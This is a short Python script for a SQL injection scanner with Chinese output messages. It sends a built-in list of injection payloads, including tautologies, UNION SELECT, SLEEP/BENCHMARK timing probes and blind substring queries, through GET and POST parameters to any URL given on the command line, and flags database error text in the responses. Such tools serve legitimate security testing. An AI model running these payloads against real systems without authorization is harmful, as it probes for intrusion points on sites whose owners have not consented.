#!/usr/bin/env python3
import requests
import re

class SQLInjectionScanner:
    def __init__(self, timeout=5):
        self.timeout = timeout
        self.payloads = [
            "' OR 1=1--",
            "' AND '1'='1",
            "' UNION SELECT 1,2,3--",
            "' OR EXISTS(SELECT * FROM users)--",
            "' OR 1=1#",
            "\" OR 1=1--",
            "admin' --",
            "' AND SLEEP(3)--",
            "' AND BENCHMARK(1000000,SHA1(1))--",
            "' OR ASCII(SUBSTRING((SELECT DATABASE()),1,1))>97--",
            "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"
        ]
    
    def scan_get(self, url):
        results = []
        
        for payload in self.payloads:
            try:
                test_url = f'{url}?id={payload}'
                response = requests.get(test_url, timeout=self.timeout)
                
                if self.detect_vulnerability(response.text):
                    results.append({
                        'type': 'SQL注入(GET)',
                        'payload': payload,
                        'url': test_url,
                        'severity': '高危',
                        'method': 'GET'
                    })
            except Exception:
                pass
        
        return results
    
    def scan_post(self, url):
        results = []
        
        for payload in self.payloads:
            try:
                data = {'id': payload, 'username': payload, 'password': payload}
                response = requests.post(url, data=data, timeout=self.timeout)
                
                if self.detect_vulnerability(response.text):
                    results.append({
                        'type': 'SQL注入(POST)',
                        'payload': payload,
                        'url': url,
                        'severity': '高危',
                        'method': 'POST'
                    })
            except Exception:
                pass
        
        return results
    
    def detect_vulnerability(self, response):
        patterns = [
            r'SQL syntax',
            r'mysql_fetch',
            r'PostgreSQL',
            r'Oracle',
            r'Microsoft SQL Server',
            r'Unknown column',
            r'Table.*doesn\'t exist',
            r'You have an error in your SQL syntax',
            r'Incorrect syntax near',
            r'Warning.*mysql',
            r'Database.*error'
        ]
        
        for pattern in patterns:
            if re.search(pattern, response, re.IGNORECASE):
                return True
        return False
    
    def scan(self, url):
        results = []
        
        results.extend(self.scan_get(url))
        results.extend(self.scan_post(url))
        
        return results

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='SQL注入检测工具')
    parser.add_argument('-u', '--url', required=True, help='目标URL')
    
    args = parser.parse_args()
    
    scanner = SQLInjectionScanner()
    results = scanner.scan(args.url)
    
    if results:
        print(f'发现SQL注入漏洞:')
        for result in results:
            print(f'  [{result["severity"]}] {result["type"]}: {result["url"]}')
    else:
        print('未发现SQL注入漏洞')

if __name__ == '__main__':
    main()